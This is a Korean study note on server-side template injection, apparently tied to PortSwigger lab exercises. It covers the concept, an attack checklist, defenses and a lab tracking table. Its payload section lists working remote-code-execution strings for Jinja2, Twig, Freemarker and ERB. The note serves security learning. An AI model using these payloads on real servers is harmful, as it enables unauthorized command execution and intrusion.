# 서버 측 템플릿 인젝션 (SSTI)

- 원문 주제: Server-side template injection
- 공식 랩 목록: [LABS.md](../../LABS.md#ssti)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

사용자 입력이 **템플릿 엔진의 코드로 해석**돼 서버에서 실행되는 취약점. 흔히 RCE로 이어진다. 엔진마다 문법이 달라(Jinja2, Twig, Freemarker, ERB 등) 먼저 엔진을 식별해야 한다.

- plaintext 컨텍스트: 템플릿 문법이 그대로 평가되는 위치에 입력이 들어감
- code 컨텍스트: 이미 템플릿 표현식 안에 입력이 들어가, 그 표현식을 탈출해야 함

## 공격 흐름 / 체크리스트

1. 입력이 템플릿에 들어가는 지점을 찾는다.
2. `${7*7}`, `{{7*7}}`, `<%= 7*7 %>` 등을 넣어 **연산이 평가되는지**(49) 본다.
3. 평가되면 엔진을 식별한다(에러 메시지, 문법별 반응).
4. 그 엔진의 객체/메서드를 타고 올라가 파일 읽기·명령 실행에 도달한다.
5. 샌드박스가 있으면 알려진 탈출 기법을 적용한다.

## 자주 쓰는 페이로드

```text
# 탐지 (평가되면 취약)
${7*7}      {{7*7}}      <%= 7*7 %>      #{7*7}

# Jinja2 (Python) - RCE
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}

# Twig (PHP)
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}

# Freemarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }

# ERB (Ruby)
<%= system("id") %>
```

## 방어 방법

- 사용자 입력을 **템플릿 소스로 쓰지 않는다**. 데이터는 변수로만 전달한다.
- 로직 없는(logic-less) 템플릿 엔진을 쓴다.
- 꼭 필요하면 샌드박스 환경에서 평가하되, 샌드박스만으로는 부족할 수 있음을 전제한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟡 중급 | [기본 서버 측 템플릿 인젝션](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic) |[풀이](01-server-side-template-injection-basic.md) |
| ⬜ | 🟡 중급 | [기본 서버 측 템플릿 인젝션 (코드 컨텍스트)](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context) |[풀이](02-server-side-template-injection-basic-code-context.md) |
| ⬜ | 🟡 중급 | [문서를 참고한 서버 측 템플릿 인젝션](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation) |[풀이](03-server-side-template-injection-using-documentation.md) |
| ⬜ | 🟡 중급 | [공개된 익스플로잇이 있는 낯선 언어의 서버 측 템플릿 인젝션](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit) |[풀이](04-server-side-template-injection-in-an-unknown-language-with-a.md) |
| ⬜ | 🟡 중급 | [사용자 제공 객체로 정보가 노출되는 서버 측 템플릿 인젝션](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-with-information-disclosure-via-user-supplied-objects) |[풀이](05-server-side-template-injection-with-information-disclosure-v.md) |
| ⬜ | 🔴 고급 | [샌드박스 환경의 서버 측 템플릿 인젝션](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-a-sandboxed-environment) |[풀이](06-server-side-template-injection-in-a-sandboxed-environment.md) |
| ⬜ | 🔴 고급 | [커스텀 익스플로잇을 쓰는 서버 측 템플릿 인젝션](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-with-a-custom-exploit) |[풀이](07-server-side-template-injection-with-a-custom-exploit.md) |

## 참고

- [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
